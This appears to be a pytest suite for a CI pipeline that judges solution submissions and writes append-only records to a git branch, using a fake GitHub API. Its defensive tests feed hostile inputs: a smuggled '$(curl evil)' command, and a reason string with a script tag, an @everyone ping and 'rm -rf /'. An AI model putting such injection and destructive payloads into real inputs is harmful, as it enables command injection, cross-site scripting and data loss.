"""tools/ci.py record pipeline: plan -> judge (the real numeric runner) -> write (records branch on a
local bare remote, fake GitHub API for first_seen and issues). RULES 3.2, 4, 5.6; W5, I4."""
from __future__ import annotations

import json
import re
import shutil
from pathlib import Path

import pytest
from ci_helpers import (FakeGitHub, Repo, Resp, check_run, ci, git, o, outputs, pr_env, pr_obj, review,
                        runs_payload, solution_doc, solution_path, summary_text)

POLICY = o.load_path_policy()
RUN_CREATED = "2026-11-25T08:00:00Z"
PR_N = 12
FIRST_RUN = "2026-11-20T09:30:00Z"


class Pipeline:
    """main (a repository whose head is the squash commit adding `path`), a bare `records` remote,
    and the API a write job reads."""

    def __init__(self, tmp: Path, solutions: dict[str, bytes] | None = None, prepare=None):
        self.tmp = tmp
        self.main = Repo(tmp / "main")
        if prepare:
            prepare(self.main)
            self.main.commit("prepare")
        self.remote = tmp / "remote.git"
        git(tmp, "init", "-q", "--bare", str(self.remote))
        self.solutions = solutions if solutions is not None else {
            solution_path(solution_doc(note="w5"), "alice"): solution_doc(note="w5")}
        for p, d in self.solutions.items():
            self.main.write(p, d)
        self.merge_sha = self.main.commit("Add a solution (#12)", date="2001-01-01T00:00:00Z")
        self.pr_head = "c" * 40
        self.early = "e" * 40
        self.run = 7000

    # -- the API ---------------------------------------------------------
    def api(self, runs: dict | None = None, commits: list[str] | None = None, contents: dict | None = None,
            pulls_for_commit: list | None = None) -> FakeGitHub:
        api = FakeGitHub()
        api.on("GET", f"/actions/runs/{self.run}", {"id": self.run, "created_at": RUN_CREATED})
        api.on("GET", f"/commits/{self.merge_sha}/pulls", pulls_for_commit if pulls_for_commit is not None else [
            pr_obj(PR_N, "alice", self.pr_head, merged_at="2026-11-24T12:00:00Z", merge_commit_sha=self.merge_sha,
                   merged_by="hculap")])
        api.on("GET", f"/pulls/{PR_N}", pr_obj(PR_N, "alice", self.pr_head, merged_at="2026-11-24T12:00:00Z",
                                                merge_commit_sha=self.merge_sha, merged_by="hculap"))
        api.on("GET", f"/pulls/{PR_N}/commits", [{"sha": c} for c in (commits or [self.early, self.pr_head])])
        blobs = contents if contents is not None else {
            (self.pr_head, p): ci.git_blob_sha(d) for p, d in self.solutions.items()}
        for p in self.solutions:
            api.on("GET", f"/contents/{p}", lambda params, body, p=p: (
                {"type": "file", "sha": blobs[(params["ref"], p)]} if (params["ref"], p) in blobs
                else Resp(404, {"message": "Not Found"})))
        allruns = runs if runs is not None else {self.early: [check_run(1, self.early, "2026-11-19T00:00:00Z")],
                                                 self.pr_head: [check_run(2, self.pr_head, FIRST_RUN)]}
        api.on("GET", "/actions/runs", lambda params, body: runs_payload(allruns.get(params.get("head_sha"), [])))
        api.on("GET", f"/pulls/{PR_N}/reviews", [review("hculap", "APPROVED", self.pr_head)])
        api.on("GET", "/issues", [])
        api.on("POST", "/issues", {"number": 99})
        return api

    def env(self, ref="refs/heads/main", main_sha=None, run=None, attempt=1) -> dict:
        run = run or self.run
        e = pr_env(self.tmp, None, event="push", action=None, head_sha=self.main.head(), run_id=run, attempt=attempt,
                   extra={"GITHUB_REF": ref, "OPP_RECORDS_REMOTE": str(self.remote),
                          "OPP_MAIN_SHA": main_sha or self.main.head()})
        return e

    # -- the three jobs --------------------------------------------------
    def plan(self, name="plan") -> tuple[Path, dict]:
        out = self.tmp / name
        env = self.env()
        assert ci.main(["plan-record", "--main", str(self.main.root), "--out", str(out)], env=env) == 0, summary_text(env)
        return out, outputs(env)

    def judge(self, plan_out: Path, name="reports") -> Path:
        rdir = self.tmp / name
        env = self.env()
        rc = ci.main(["judge", "--repo", str(self.main.root), "--targets", str(plan_out / "targets"), "--out",
                      str(rdir / "numeric-reports" / "reports")], env=env)
        assert rc == 0, summary_text(env)
        return rdir

    def write(self, plan_out: Path, rdir: Path, api=None, env=None, cmd="write-records") -> tuple[int, dict, FakeGitHub]:
        api = api or self.api()
        env = env or self.env()
        work = self.tmp / f"work-{env['GITHUB_RUN_ID']}-{env['GITHUB_RUN_ATTEMPT']}"
        shutil.rmtree(work, ignore_errors=True)
        rc = ci.main([cmd, "--main", str(self.main.root), "--plan", str(plan_out / "plan"), "--reports", str(rdir),
                      "--work", str(work)], api=api, env=env)
        return rc, env, api

    def records(self) -> dict[str, bytes]:
        if not git(self.remote, "for-each-ref", "refs/heads/records"):
            return {}
        names = git(self.remote, "ls-tree", "-r", "--name-only", "records").splitlines()
        return {n: subprocess_show(self.remote, f"records:{n}") for n in names}


def subprocess_show(repo: Path, spec: str) -> bytes:
    import subprocess
    return subprocess.run(["git", "-C", str(repo), "show", spec], check=True, capture_output=True).stdout


def report_files(rdir: Path) -> list[Path]:
    return sorted((rdir / "numeric-reports" / "reports").glob("*.json"))


# ---------------------------------------------------------------------------
# W5: the record lands at the contract path, validates, and names its commits
# ---------------------------------------------------------------------------

@pytest.mark.W5
@pytest.mark.I4
@pytest.mark.req("R-B-85", "R-B-112", "R-B-212", "R-B-214", "R-B-215", "R-B-216", "R-E-187", "R-C-18",
                 "R-C-103", "R-A-104", "R-E-202")
def test_the_record_pipeline_end_to_end(tmp_path):
    pl = Pipeline(tmp_path)
    (path, data), = pl.solutions.items()
    plan_out, out = pl.plan()
    assert out["count"] == "1" and out["numeric"] == "true" and out["records_sha"] == ""
    plan_doc = json.loads((plan_out / "plan" / "targets.json").read_text())
    assert not (plan_out / "plan" / "files").exists()      # the writer gets no submission bytes
    assert plan_doc["kind"] == "record" and plan_doc["targets"][0]["kind"] == "record"
    rdir = pl.judge(plan_out)
    rc, env, api = pl.write(plan_out, rdir)
    assert rc == 0, summary_text(env)
    files = pl.records()
    spec = o.spec_id(pl.main.root, "selftest/n-0002")
    want = o.record_path("selftest/n-0002", o.sha256_id(data), spec, f"gh-{pl.run}-1", path)
    assert set(files) == {want, o.manifest_path(spec)}
    rec = json.loads(files[want])
    assert o.validate(rec, "record") == []
    assert rec["problem"] == "selftest/n-0002" and rec["submission"]["sha256"] == o.sha256_id(data)
    assert rec["submission"]["path"] == path and rec["submission"]["author"] == "alice"
    assert rec["submission"]["pr"] == PR_N and rec["submission"]["head_sha"] == pl.pr_head
    assert rec["submission"]["first_seen"] == FIRST_RUN and rec["submission"]["first_seen_basis"] == "check-run"
    assert rec["spec"] == {"spec_id": spec, "env_id": rec["spec"]["env_id"], "main_sha": pl.merge_sha}
    assert rec["run"]["run_id"] == f"gh-{pl.run}-1" and rec["run"]["kind"] == "record"
    assert rec["result"]["outcome"] == "accepted" and o.Enclosure.of(rec["result"]["score"])
    assert rec["review"] == {"approved_by": ["hculap"], "merged_by": "hculap", "merged_at": "2026-11-24T12:00:00Z"}
    man = json.loads(files[o.manifest_path(spec)])
    assert o.manifest_spec_id(man) == spec and man["env_id"] == rec["spec"]["env_id"]
    assert outputs(env)["records_sha"] == git(pl.remote, "rev-parse", "records")
    assert api.posts("/issues") == []

    # idempotent: a later push plans nothing for this path
    _, out2 = pl.plan("plan2")
    assert out2["count"] == "0"


@pytest.mark.I4
@pytest.mark.req("R-B-120", "R-B-112")
def test_a_later_run_only_adds_files(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    assert pl.write(plan_out, rdir)[0] == 0
    first = git(pl.remote, "rev-parse", "records")
    # a new specification (version bump and a changed verifier) makes the same path a reverify target
    yaml_p = pl.main.root / "problems" / "selftest" / "problem.yaml"
    text = yaml_p.read_text()
    cur = int(re.search(r"\nversion: (\d+)\n", text).group(1))   # the live family moves (e2e I3)
    yaml_p.write_text(text.replace(f"\nversion: {cur}\n", f"\nversion: {cur + 1}\n", 1))
    ver = pl.main.root / "problems" / "selftest" / "verifier.py"
    ver.write_text(ver.read_text() + "\n# a change that moves spec_id\n")
    pl.main.commit("bump")
    plan2, out2 = pl.plan("plan2")
    assert out2["count"] == "1"
    assert json.loads((plan2 / "plan" / "targets.json").read_text())["targets"][0]["kind"] == "reverify"
    rdir2 = pl.judge(plan2, "reports2")
    pl.run = 7001
    rc, env, _ = pl.write(plan2, rdir2)
    assert rc == 0, summary_text(env)
    second = git(pl.remote, "rev-parse", "records")
    changed = git(pl.remote, "diff", "--name-status", first, second).splitlines()
    assert changed and all(line.startswith("A\t") for line in changed), changed
    recs = [json.loads(v) for k, v in pl.records().items() if k.startswith("records/")]
    assert sorted(r["run"]["kind"] for r in recs) == ["record", "reverify"]
    assert len({(r["submission"]["sha256"], r["spec"]["spec_id"], r["run"]["run_id"]) for r in recs}) == 2


@pytest.mark.I4
@pytest.mark.req("R-B-120")
def test_a_run_in_a_migrated_environment_adds_a_record_beside_the_earlier_one(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    assert pl.write(plan_out, pl.judge(plan_out))[0] == 0
    first, before = git(pl.remote, "rev-parse", "records"), pl.records()
    env_before = o.env_id(o.numeric_env(pl.main.root, "selftest"))
    # migrate the environment and nothing else a person writes: the verifier's PEP 723
    # `[tool.uv] exclude-newer`, which RULES 2.2 hashes into env_id (and so into spec_id)
    ver = pl.main.root / "problems" / "selftest" / "verifier.py"
    text = ver.read_text()
    old = re.search(r'(?m)^# exclude-newer = "([^"]+)"$', text).group(1)
    assert old < "2026-11-02T00:00:00Z", old
    ver.write_text(text.replace(f'# exclude-newer = "{old}"', '# exclude-newer = "2026-11-02T00:00:00Z"', 1))
    pl.main.commit("migrate the verifier environment")
    env_after = o.env_id(o.numeric_env(pl.main.root, "selftest"))
    assert env_after != env_before
    plan2, out2 = pl.plan("plan2")
    assert out2["count"] == "1"
    assert json.loads((plan2 / "plan" / "targets.json").read_text())["targets"][0]["kind"] == "reverify"
    rdir2 = pl.judge(plan2, "reports2")
    pl.run = 7001
    rc, env, _ = pl.write(plan2, rdir2)
    assert rc == 0, summary_text(env)
    changed = git(pl.remote, "diff", "--name-status", first, git(pl.remote, "rev-parse", "records")).splitlines()
    assert changed and all(line.startswith("A\t") for line in changed), changed
    after = pl.records()
    assert {k: after.get(k) for k in before} == before, "an earlier record file changed"
    (old_name,) = [k for k in before if k.startswith("records/")]
    (new_name,) = [k for k in after if k.startswith("records/") and k not in before]
    old_rec, new_rec = json.loads(before[old_name]), json.loads(after[new_name])
    assert old_rec["spec"]["env_id"] == env_before and new_rec["spec"]["env_id"] == env_after
    assert new_rec["submission"] == old_rec["submission"] and new_rec["run"]["kind"] == "reverify"
    assert new_rec["spec"]["spec_id"] != old_rec["spec"]["spec_id"]
    manifest = json.loads(after[o.manifest_path(new_rec["spec"]["spec_id"])])
    assert manifest["env_id"] == env_after and o.env_id(manifest["env"]) == env_after


# ---------------------------------------------------------------------------
# The writer's guards (R-A-104)
# ---------------------------------------------------------------------------

@pytest.mark.req("R-A-104")
@pytest.mark.parametrize("case, why", [
    ("branch", "only from runs on refs/heads/main"),
    ("main-sha", "not the commit the plan used"),
])
def test_records_are_written_only_by_main_runs_on_the_planned_commit(tmp_path, case, why):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    env = pl.env(ref="refs/heads/slice/workflows") if case == "branch" else pl.env(main_sha="d" * 40)
    rc, env, _ = pl.write(plan_out, rdir, env=env)
    assert rc == 1 and why in summary_text(env)
    assert pl.records() == {}


def test_a_pr_check_plan_is_never_stored(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    tj = plan_out / "plan" / "targets.json"
    doc = json.loads(tj.read_text())
    doc["kind"], doc["head_sha"] = "pr-check", "c" * 40
    for t in doc["targets"]:
        del t["kind"]
    tj.write_text(json.dumps(doc))
    rc, env, _ = pl.write(plan_out, tmp_path / "none")
    assert rc == 1 and "takes record, reverify, reference targets, not pr-check" in summary_text(env)


# ---------------------------------------------------------------------------
# Judge output is data (R-C-18, R-C-19, R-E-149)
# ---------------------------------------------------------------------------

@pytest.fixture
def judged(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    return pl, plan_out, rdir


HOSTILE = [
    ("submission_sha256", "sha256:" + "0" * 64, "names no planned target"),
    ("spec_id", "sha256:" + "1" * 64, "spec_id differs"),
    ("env_id", "sha256:" + "2" * 64, "env_id differs"),
    ("main_sha", "3" * 40, "main_sha is not the commit"),
    ("kind", "audit", "kind differs"),
    ("runner", "opp-judge-lean/1", "runner does not match"),
    ("path", "problems/selftest/solutions/n-0002/alice/2026-11-20-0000000.json", "names no planned target"),
    ("problem", "selftest/n-0003", "problem or path differs"),
    ("contract", "opp-judge-output/2", "does not validate"),
    ("extra", "$(curl evil)", "does not validate"),
    ("score", {"lo": "0.6", "hi": "0.5"}, "score is not an enclosure"),
    ("reason", "x" * 500, "does not validate"),
]


@pytest.mark.req("R-C-18", "R-C-19", "R-E-149")
@pytest.mark.parametrize("field, value, why", HOSTILE)
def test_a_hostile_or_mismatched_judge_report_is_rejected(judged, field, value, why):
    pl, plan_out, rdir = judged
    f = report_files(rdir)[0]
    rep = json.loads(f.read_text())
    rep[field] = value
    f.write_text(json.dumps(rep))
    rc, env, api = pl.write(plan_out, rdir)
    text = summary_text(env)
    assert rc == 1 and "REJECTED" in text and why in text, text
    assert [k for k in pl.records() if k.startswith("records/")] == []


@pytest.mark.req("R-E-149")
@pytest.mark.parametrize("raw", [b"not json", b'{"a": NaN}', b"[1, 2]", b'{"a": 1, "a": 2}', b"{" * 100 + b"}" * 100])
def test_unparseable_reports_are_rejected(judged, raw):
    pl, plan_out, rdir = judged
    report_files(rdir)[0].write_bytes(raw)
    rc, env, _ = pl.write(plan_out, rdir)
    assert rc == 1 and "REJECTED" in summary_text(env)
    assert [k for k in pl.records() if k.startswith("records/")] == []


@pytest.mark.req("R-E-149")
def test_a_second_report_for_one_target_is_rejected(judged):
    """SR2-01: a second report for one target no longer loses to the first: neither is used, nothing is
    written for that target and an issue names it (tests/ci/test_security.py has the forged case)."""
    pl, plan_out, rdir = judged
    f = report_files(rdir)[0]
    shutil.copy(f, f.with_name("99.json"))
    rc, env, api = pl.write(plan_out, rdir)
    assert rc == 1 and "2 reports for one target" in summary_text(env)
    assert [k for k in pl.records() if k.startswith("records/")] == []
    assert any(i["title"].startswith("duplicate reports: selftest/n-0002 ") for i in api.posts("/issues"))


def test_a_missing_report_writes_nothing_and_is_retried(judged):
    pl, plan_out, rdir = judged
    report_files(rdir)[0].unlink()
    rc, env, _ = pl.write(plan_out, rdir)
    assert rc == 0 and "1 planned target(s) without a valid report" in summary_text(env)
    assert pl.records() == {}
    assert pl.plan("again")[1]["count"] == "1"


# ---------------------------------------------------------------------------
# Issues (R-C-91, R-C-92, R-C-40)
# ---------------------------------------------------------------------------

def _as(rdir: Path, **change):
    f = report_files(rdir)[0]
    rep = json.loads(f.read_text())
    rep.update(change)
    f.write_text(json.dumps(rep))


@pytest.mark.req("R-C-91", "R-C-92", "R-C-40")
def test_a_rejected_record_run_opens_an_issue_from_validated_data_only(judged):
    pl, plan_out, rdir = judged
    _as(rdir, outcome="rejected", code="constraint", reason="@everyone <script>alert(1)</script> `rm -rf /`",
        score=None)
    rc, env, api = pl.write(plan_out, rdir)
    assert rc == 0, summary_text(env)
    (issue,) = api.posts("/issues")
    assert issue["title"].startswith("record: the record run rejected selftest/n-0002 ")
    assert "constraint" in issue["body"] and "<script>" not in issue["body"] and "@everyone" not in issue["body"]
    assert "rm -rf" not in issue["title"] + issue["body"]
    rec = json.loads(next(v for k, v in pl.records().items() if k.startswith("records/")))
    assert rec["result"]["outcome"] == "rejected"


@pytest.mark.req("R-C-92")
def test_an_open_issue_with_the_same_title_gets_a_comment(judged):
    pl, plan_out, rdir = judged
    _as(rdir, outcome="rejected", code="constraint", reason="no", score=None)
    api = pl.api()
    sha = json.loads(report_files(rdir)[0].read_text())["submission_sha256"]
    title = f"record: the record run rejected selftest/n-0002 {o.bare_hex(sha)[:12]}"
    # the writer's own open issue (SR5-03: only an issue github-actions[bot] opened is the writer's)
    api.on("GET", "/issues", [{"number": 5, "title": title, "user": {"login": ci.BOT_NAME}}])
    api.on("POST", "/issues/5/comments", {"id": 1})
    rc, env, api = pl.write(plan_out, rdir, api=api)
    assert rc == 0 and api.posts("/issues") == [] and len(api.posts("/issues/5/comments")) == 1


def test_an_error_run_is_retried_and_three_failures_open_an_issue(tmp_path):
    pl = Pipeline(tmp_path)
    for attempt in range(1, 4):
        plan_out, out = pl.plan(f"plan{attempt}")
        assert out["count"] == "1"
        rdir = pl.judge(plan_out, f"reports{attempt}")
        _as(rdir, outcome="error", code="infrastructure", reason="runner lost", score=None)
        pl.run = 7100 + attempt
        rc, env, api = pl.write(plan_out, rdir)
        assert rc == 0, summary_text(env)
        titles = [i["title"] for i in api.posts("/issues")]
        assert titles == ([] if attempt < 3 else [titles[0]])
        if attempt == 3:
            assert titles[0].startswith("record failed: selftest/n-0002") and "after 3 attempts" in titles[0]
    _, out = pl.plan("plan4")
    assert out["count"] == "0"           # exhausted: left for a maintainer


@pytest.mark.W8
@pytest.mark.req("R-A-110", "R-B-128")
def test_a_contradicting_evaluation_opens_an_issue(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    assert pl.write(plan_out, rdir)[0] == 0
    # an audit of the same result that ends rejected contradicts the accepted record
    env = pl.env()
    audit_out = tmp_path / "audit-plan"
    assert ci.main(["audit-plan", "--main", str(pl.main.root), "--out", str(audit_out), "--partitions", "1"],
                   env=env) == 0
    ardir = tmp_path / "audit-reports"
    assert ci.main(["judge", "--repo", str(pl.main.root), "--targets", str(audit_out / "targets"), "--out",
                    str(ardir / "numeric-reports" / "reports")], env=env) == 0
    _as(ardir, outcome="rejected", code="constraint", reason="disagrees", score=None)
    pl.run = 7200
    rc, env, api = pl.write(audit_out, ardir, cmd="audit-report")
    assert rc == 0, summary_text(env)
    titles = [i["title"] for i in api.posts("/issues")]
    assert any(t.startswith("contradiction: evaluations of selftest/n-0002") for t in titles), titles
    kinds = sorted(json.loads(v)["run"]["kind"] for k, v in pl.records().items() if k.startswith("records/"))
    assert kinds == ["audit", "record"]


# ---------------------------------------------------------------------------
# The target set (RULES 4, PLAN 2.7)
# ---------------------------------------------------------------------------

def fake_record(sol_path: str, data: bytes, spec: str, outcome: str, run: int, kind: str = "record") -> tuple[str, dict]:
    doc = {"problem": "selftest/n-0002", "run": {"kind": kind, "run_id": f"gh-{run}-1"},
           "submission": {"sha256": o.sha256_id(data), "path": sol_path}, "spec": {"spec_id": spec},
           "result": {"outcome": outcome, "score": None}}
    return f"records/x/{run}.json", doc


@pytest.mark.parametrize("history, expect", [
    ([], "record"),
    ([("accepted", "record")], None),
    ([("rejected", "record")], None),
    ([("error", "record")], "record"),
    ([("error", "record"), ("inconclusive", "reverify")], "record"),
    ([("error", "record"), ("error", "record"), ("inconclusive", "record")], "exhausted"),
    ([("accepted", "audit")], "record"),
    ([("accepted", "old-spec")], "reverify"),
])
def test_the_target_set_is_per_path_and_current_spec_with_three_attempts(tmp_path, history, expect):
    data = solution_doc(note="ts")
    path = solution_path(data, "alice")
    main = Repo(tmp_path / "main")
    main.write(path, data)
    main.commit("add")
    spec = o.spec_id(main.root, "selftest/n-0002")
    recs = []
    for i, (outcome, kind) in enumerate(history):
        if kind == "old-spec":
            recs.append(fake_record(path, data, "sha256:" + "9" * 64, outcome, 100 + i))
        else:
            recs.append(fake_record(path, data, spec, outcome, 100 + i, kind))
    targets, exhausted = ci.record_target_set(main.root, recs, POLICY)
    if expect is None:
        assert targets == [] and exhausted == []
    elif expect == "exhausted":
        assert targets == [] and [e["path"] for e in exhausted] == [path]
    else:
        assert [(t["path"], t["kind"]) for t in targets] == [(path, expect)]


def test_a_copy_at_another_path_is_its_own_target(tmp_path):
    data = solution_doc(note="copy")
    a, b = solution_path(data, "alice"), solution_path(data, "bob")
    main = Repo(tmp_path / "main")
    main.write(a, data)
    main.write(b, data)
    main.commit("add")
    spec = o.spec_id(main.root, "selftest/n-0002")
    targets, _ = ci.record_target_set(main.root, [fake_record(a, data, spec, "accepted", 1)], POLICY)
    assert [t["path"] for t in targets] == [b]


@pytest.mark.req("R-F-103")
def test_solutions_of_draft_families_get_no_record(tmp_path):
    """A real family (thomson) stays draft until a person publishes it, so the build records nothing for it."""
    def prepare(main):
        src, dst = main.root / "problems" / "selftest", main.root / "problems" / "thomson"
        shutil.copytree(src, dst)
        text = (dst / "problem.yaml").read_text().replace("id: selftest", "id: thomson").replace(
            "selftest: true ", "selftest: false ")
        (dst / "problem.yaml").write_text(text)
    data = json.loads(solution_doc(note="t"))
    data["problem"] = "thomson/n-0002"
    raw = (json.dumps(data, indent=2) + "\n").encode()
    path = solution_path(raw, "alice", family="thomson")
    main = Repo(tmp_path / "main")
    prepare(main)
    main.write(path, raw)
    main.commit("add")
    targets, _ = ci.record_target_set(main.root, [], POLICY)
    assert targets == []
    sols, notes = ci.main_solutions(main.root, POLICY)
    assert sols == [] and any("not open" in n for n in notes)


# ---------------------------------------------------------------------------
# first_seen (RULES 5.6, D-008)
# ---------------------------------------------------------------------------

def origin_of(pl: Pipeline, api: FakeGitHub) -> dict:
    (path, data), = pl.solutions.items()
    prio = ci.Priority(api)
    return ci.submission_origin(api, prio, pl.main.root, pl.merge_sha, path, ci.git_blob_sha(data), RUN_CREATED)


@pytest.mark.req("R-C-99", "R-C-102", "R-C-103")
def test_first_seen_is_the_earliest_run_on_a_commit_holding_the_merged_bytes(tmp_path):
    pl = Pipeline(tmp_path)
    (path, data), = pl.solutions.items()
    mid = "d" * 40
    blob = ci.git_blob_sha(data)
    contents = {(pl.early, path): "0" * 40, (mid, path): blob, (pl.pr_head, path): blob}
    runs = {pl.early: [check_run(1, pl.early, "2026-11-01T00:00:00Z")],          # other content: reserves nothing
            mid: [check_run(2, mid, "2026-11-22T00:00:00Z"), check_run(3, mid, "2026-11-21T00:00:00Z")],
            pl.pr_head: [check_run(4, pl.pr_head, "2026-11-23T00:00:00Z")]}
    info = origin_of(pl, pl.api(runs=runs, commits=[pl.early, mid, pl.pr_head], contents=contents))
    assert info["first_seen"] == "2026-11-21T00:00:00Z" and info["first_seen_basis"] == "check-run"
    assert info["pr"] == PR_N and info["head_sha"] == pl.pr_head


@pytest.mark.req("R-C-101")
def test_a_run_on_a_commit_force_pushed_away_earns_nothing(tmp_path):
    pl = Pipeline(tmp_path)
    (path, data), = pl.solutions.items()
    gone = "f" * 40
    blob = ci.git_blob_sha(data)
    runs = {gone: [check_run(1, gone, "2026-11-01T00:00:00Z")], pl.pr_head: [check_run(2, pl.pr_head, FIRST_RUN)]}
    info = origin_of(pl, pl.api(runs=runs, commits=[pl.pr_head], contents={(pl.pr_head, path): blob, (gone, path): blob}))
    assert info["first_seen"] == FIRST_RUN


def test_a_run_of_another_workflow_does_not_count(tmp_path):
    pl = Pipeline(tmp_path)
    runs = {pl.pr_head: [check_run(1, pl.pr_head, "2026-11-01T00:00:00Z", path=".github/workflows/other.yml"),
                         check_run(2, pl.pr_head, FIRST_RUN)]}
    assert origin_of(pl, pl.api(runs=runs))["first_seen"] == FIRST_RUN


@pytest.mark.req("R-C-105")
def test_commit_dates_have_no_effect(tmp_path):
    pl = Pipeline(tmp_path)          # the squash commit is dated 2001-01-01
    info = origin_of(pl, pl.api())
    assert info["first_seen"] == FIRST_RUN


def test_the_head_is_the_last_qualifying_commit_when_the_pr_head_lost_the_file(tmp_path):
    pl = Pipeline(tmp_path)
    (path, data), = pl.solutions.items()
    mid = "d" * 40
    contents = {(mid, path): ci.git_blob_sha(data)}
    runs = {mid: [check_run(2, mid, FIRST_RUN)]}
    info = origin_of(pl, pl.api(runs=runs, commits=[mid, pl.pr_head], contents=contents))
    assert info["head_sha"] == mid and info["first_seen"] == FIRST_RUN


def test_without_a_qualifying_run_first_seen_is_the_merge_time(tmp_path):
    pl = Pipeline(tmp_path)
    info = origin_of(pl, pl.api(runs={}))
    assert info["first_seen"] == "2026-11-24T12:00:00Z" and info["first_seen_basis"] == "merged_at"


def test_a_direct_push_has_no_pr_and_uses_the_record_run(tmp_path):
    pl = Pipeline(tmp_path)
    info = origin_of(pl, pl.api(pulls_for_commit=[]))
    assert info == {"pr": None, "head_sha": None, "first_seen": RUN_CREATED, "first_seen_basis": "record-run",
                    "review": None, "pr_author": None}


@pytest.mark.parametrize("route", ["/actions/runs", f"/pulls/{PR_N}/commits", f"/pulls/{PR_N}"])
def test_first_seen_fails_on_api_errors(tmp_path, route):
    pl = Pipeline(tmp_path)
    api = pl.api()
    api.on("GET", route, Resp(500, {"message": "boom"}))
    with pytest.raises(ci.APIError, match="HTTP 500"):
        origin_of(pl, api)


def test_the_writer_stops_on_an_api_error_and_writes_nothing(tmp_path):
    pl = Pipeline(tmp_path)
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    api = pl.api()
    api.on("GET", "/actions/runs", Resp(403, {"message": "rate limited"}))
    rc, env, _ = pl.write(plan_out, rdir, api=api)
    assert rc == 1 and "HTTP 403" in summary_text(env)
    assert pl.records() == {}


def test_too_many_pr_commits_fail_closed(tmp_path):
    pl = Pipeline(tmp_path)
    for count in (250, ci.PR_COMMIT_CAP + 1):      # SR3-01: one page of commits; the gate refuses more
        api = pl.api(commits=[f"{i:040x}" for i in range(count)])
        with pytest.raises(ci.APIError, match=f"more than {ci.PR_COMMIT_CAP} commits"):
            origin_of(pl, api)


def test_a_merged_prs_origin_is_read_within_its_budget_and_a_cut_writes_nothing(tmp_path):
    """SR3-01: run listings are kept by commit, so anyone can lengthen those of a merged PR's commits
    (here 800 runs on each of 20). The origin is read in at most ORIGIN_CALLS calls; past them the write
    job fails (RULES 5.6: it is retried on the next run) and nothing is written, so nobody is credited."""
    pl = Pipeline(tmp_path)
    (path, data), = pl.solutions.items()
    blob = ci.git_blob_sha(data)
    commits = [f"{i:040x}" for i in range(ci.PR_COMMIT_CAP - 1)] + [pl.pr_head]
    runs = {c: [check_run(1 + 10_000 * k + j, c, FIRST_RUN) for j in range(800)] for k, c in enumerate(commits)}
    contents = {(c, path): blob for c in commits}
    api = pl.api(runs=runs, commits=commits, contents=contents)
    with pytest.raises(ci.ReadLimit, match="budget is spent"):
        origin_of(pl, api)
    assert api.calls == ci.ORIGIN_CALLS, api.calls
    plan_out, _ = pl.plan()
    rdir = pl.judge(plan_out)
    rc, env, _ = pl.write(plan_out, rdir, api=pl.api(runs=runs, commits=commits, contents=contents))
    assert rc == 1 and "budget is spent" in summary_text(env)
    assert pl.records() == {}


# ---------------------------------------------------------------------------
# Pushing to records: orphan on first use, append-only, retry with a rebase (RULES 3.2, I4)
# ---------------------------------------------------------------------------

def writes_for(files: dict[str, bytes]) -> ci.Writes:
    w = ci.Writes()
    w.files.update(files)
    return w


@pytest.mark.I4
def test_push_creates_the_orphan_branch_and_retries_after_a_concurrent_push(tmp_path):
    remote = tmp_path / "remote.git"
    git(tmp_path, "init", "-q", "--bare", str(remote))
    rec = tmp_path / "rec"
    assert ci.fetch_records(str(remote), rec, {}) is None
    first = ci.push_records(rec, str(remote), {}, writes_for({"records/a/b/c.json": b"1\n"}), "first")
    assert first == git(remote, "rev-parse", "records")
    assert git(remote, "rev-list", "--count", "records") == "1"          # an orphan root commit
    # a writer that fetched before another run pushed: the first push is rejected, then rebased
    stale = tmp_path / "stale"
    ci.fetch_records(str(remote), stale, {})
    other = tmp_path / "other"
    ci.fetch_records(str(remote), other, {})
    ci.push_records(other, str(remote), {}, writes_for({"records/a/b/d.json": b"2\n"}), "other")
    new = ci.push_records(stale, str(remote), {}, writes_for({"records/a/b/e.json": b"3\n"}), "stale")
    names = git(remote, "ls-tree", "-r", "--name-only", "records").splitlines()
    assert sorted(names) == ["records/a/b/c.json", "records/a/b/d.json", "records/a/b/e.json"]
    assert new == git(remote, "rev-parse", "records")
    assert git(remote, "rev-list", "--count", "records") == "3"          # nothing was rewritten


@pytest.mark.I4
def test_push_never_modifies_an_existing_record(tmp_path):
    remote = tmp_path / "remote.git"
    git(tmp_path, "init", "-q", "--bare", str(remote))
    rec = tmp_path / "rec"
    ci.fetch_records(str(remote), rec, {})
    ci.push_records(rec, str(remote), {}, writes_for({"records/a/b/c.json": b"1\n"}), "first")
    rec2 = tmp_path / "rec2"
    ci.fetch_records(str(remote), rec2, {})
    with pytest.raises(ci.CIError, match="already exists; records are append-only"):
        ci.push_records(rec2, str(remote), {}, writes_for({"records/a/b/c.json": b"changed\n"}), "again")
    assert subprocess_show(remote, "records:records/a/b/c.json") == b"1\n"


def test_a_manifest_with_different_hashed_fields_is_never_rewritten(tmp_path):
    main = Repo(tmp_path / "main")
    stored = o.stored_manifest(main.root, "selftest/n-0002", main.head())
    path = o.manifest_path(stored["spec_id"])
    remote = tmp_path / "remote.git"
    git(tmp_path, "init", "-q", "--bare", str(remote))
    rec = tmp_path / "rec"
    ci.fetch_records(str(remote), rec, {})
    bad = dict(stored, env_id="sha256:" + "0" * 64)
    w = writes_for({path: (json.dumps(bad) + "\n").encode()})
    ci.push_records(rec, str(remote), {}, w, "seed a conflicting manifest")
    rec2 = tmp_path / "rec2"
    ci.fetch_records(str(remote), rec2, {})
    w2 = writes_for({"records/x/y/z.json": b"{}\n"})
    w2.manifests[path] = stored
    with pytest.raises(ci.CIError, match="different hashed fields"):
        ci.push_records(rec2, str(remote), {}, w2, "conflict")
    # the same manifest with another main_sha is a confirmation, not a conflict
    assert not ci.manifest_conflict(dict(stored, main_sha="f" * 40), stored)
